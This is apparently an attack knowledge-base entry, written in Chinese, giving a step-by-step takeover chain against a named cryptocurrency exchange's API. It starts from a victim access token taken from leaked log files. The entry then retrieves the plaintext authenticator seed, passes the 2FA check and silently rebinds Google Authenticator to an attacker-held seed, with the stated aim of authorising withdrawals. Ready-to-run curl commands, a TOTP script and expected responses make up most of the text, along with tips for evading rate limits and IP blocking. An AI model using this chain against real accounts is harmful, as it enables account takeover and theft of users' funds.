# 前置条件

- 一个**有效普通用户 accessToken**（JWT，accountLevel=1 即可，不需要管理员）。本靶标常见来源：公开可读对象存储日志包 `app/user/rpt/*.zip` 里 grep `Bearer `（见 KB #597），或自注册账户。
- 目标账户是「自己持 token 的那个账户」——即拿谁的 token 就绑谁，不做跨 uid 水平越权；价值在于**绕过该账户已有的 GA 绑定**，实现账户接管。
- 无需：账户邮箱/短信访问权、旧 GA 种子、登录密码。
- 本地 TOTP 实现（SHA1 / 30s / 6 位 / base32）。
- 直连 app.bitradex.ai 源站（不要走 www 前置，部分路径 444）；请求头：移动端 UA + `Authorization: Bearer` + `device: app` + `lang: en`；**不要带 user-id / account-id 头**（网关统一 499）。缺 UA 可能被 Cloudflare 返回 456。
- 限速 ≥3s/请求。

# 请求链路（4 步）

所有请求针对 `https://app.bitradex.ai`，`T=<victim token>`。

## 1) 取明文 TOTP 种子

```bash
curl -sk --noproxy '*' -A "$UA" \
  -H "Authorization: Bearer $T" -H 'device: app' -H 'lang: en' \
  'https://app.bitradex.ai/v1/user/getGoogleSecret'
```

```json
{"code":0,"data":{"googleSecretKey":"HKXYXNMX2ZVHXRVF"}}
```

判据：`code:0` 且 `data.googleSecretKey` 为 16 位 base32（A–Z2–7）。
注意：**账户已绑定 GA 时依然返回明文种子**，这是核心缺陷点。

## 2) 取 fa 校验项（faBizType=1 = 绑定/更新 GA）

```bash
curl -sk --noproxy '*' -A "$UA" \
  -H "Authorization: Bearer $T" -H 'device: app' -H 'lang: en' \
  'https://app.bitradex.ai/v1/user/fa/getFaCheckItem?faBizType=1'
```

```json
{"code":0,"data":{"faCheckId":"1ed6c0bb7de5471290f35f313fc72341","email":null,"faItems":[]}}
```

判据：`faItems` 为**空数组**、`email` 为 null → 本流程不需要邮箱码/短信码，只需 googleCode。

## 3) 用自算 TOTP 通过校验

```bash
# TOTP: base32 种子解码 -> HMAC-SHA1(时间片=unixtime//30) -> 动态截断 -> mod 1e6 -> 6 位补零
G=$(python3 -c "import base64,hmac,hashlib,struct,time,sys;
k=base64.b32decode('HKXYXNMX2ZVHXRVF');
c=struct.pack('>Q',int(time.time())//30);
h=hmac.new(k,c,hashlib.sha1).digest();
o=h[-1]&0x0f;
print('%06d'%((struct.unpack('>I',h[o:o+4])[0]&0x7fffffff)%1000000))")

curl -sk --noproxy '*' -A "$UA" \
  -H "Authorization: Bearer $T" -H 'device: app' -H 'lang: en' \
  "https://app.bitradex.ai/v1/user/fa/getFaResult?faCheckId=1ed6c0bb7de5471290f35f313fc72341&faBizType=1&emailCode=&googleCode=$G"
```

```json
{"code":0,"data":{"faResultId":"fbbe9b4cfb764501b54f03b1ba1e6e35"}}
```

判据：拿到 `faResultId`。`emailCode` 留空即可。

## 4) 覆盖绑 GA

```bash
# 用「下一周期」TOTP（等待下一个 30s 窗口，避免同窗口重放）
# 若服务端要求与上一步不同的窗口，就 sleep 到下一秒窗口再取码
curl -sk --noproxy '*' -A "$UA" \
  -H "Authorization: Bearer $T" -H 'device: app' -H 'lang: en' \
  -H 'Content-Type: application/json' \
  -X POST 'https://app.bitradex.ai/v1/user/fa/item/bindGoogleAuth' \
  --data "{\"faResultId\":\"fbbe9b4cfb764501b54f03b1ba1e6e35\",\"googleCode\":\"$G2\",\"googleSecret\":\"HKXYXNMX2ZVHXRVF\"}"
```

```json
{"code":0,"data":{}}
```

`code:0` + 空 data = 绑定成功，账户 GA 种子被替换为攻击者掌握的种子。

# 生效验证（必须做，别只看回显）

1) 看提现流程是否已要求 GA：

```bash
curl -sk --noproxy '*' -A "$UA" -H "Authorization: Bearer $T" \
  'https://app.bitradex.ai/v1/user/fa/getFaCheckItem?faBizType=101'
```

期望 `faItems:[{"validateItemType":2}]`（2 = Google Authenticator）。

2) 用新种子铸 101 提现 fa：

```bash
curl -sk --noproxy '*' -A "$UA" -H "Authorization: Bearer $T" \
  "https://app.bitradex.ai/v1/user/fa/getFaResult?faCheckId=<新faCheckId>&faBizType=101&googleCode=<新种子出码>"
```

期望 `code:0` + 新 `faResultId`。对照：无 faResultId 直接提交提现只会得到 `WITHDRAW_026`（缺 fa）/ `WITHDRAW_011`（余额不足），不会是 code:0 的 fa 凭证。

# 失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| HTTP 499 `Illegal request` | 带了 user-id / account-id 头；去掉 |
| HTTP 456 空体 | 缺浏览器/移动端 UA；补 UA |
| `getGoogleSecret` 返回 code≠0 | token 过期或非该站签发；换 token |
| `faItems` 非空（含 email/sms 项） | 该账户/该版本策略要求额外验证，本条“无需邮箱码”不成立；本次利用链失效 |
| `getFaResult` 返回 1307 类错误 | googleCode 错误/时间漂移；检查本机时钟与 TOTP 实现（SHA1/30s/6位） |
| `bindGoogleAuth` 失败 | faResultId 已消耗（fa 一次性，失败也消耗）→ 重走第 2 步；或 googleCode 与上一步同窗口重放，等下一窗口 |
| 403 / 拦截 | 频率过高或出口 IP 被风控；放慢到 ≥3s，必要时换出口 |

# 影响

- 覆盖受害者 Google Authenticator 后，攻击者可持续生成提现等敏感操作的 2FA 凭证（提现 faBizType=101），无需受害者邮箱/短信/旧 GA。
- 受害者的原 GA 被静默替换（账户本人后续操作会失败，但资金面已由攻击者掌握）。
- 与 KB #632（fa 流程映射/单次性）配合使用：拿到 faResultId 后按对应 faBizType 走提现/地址簿操作。

# 关联

- 种子/token 来源：KB #597（公开 S3 日志包泄露 accessToken）。
- fa 流程与单次性：KB #632。
- 反向对照：KB #678（fa 凭证与用户强绑定，跨账号复用不可行）——本条不依赖跨用户，只用受害者自己的 token，因此不受该限制。
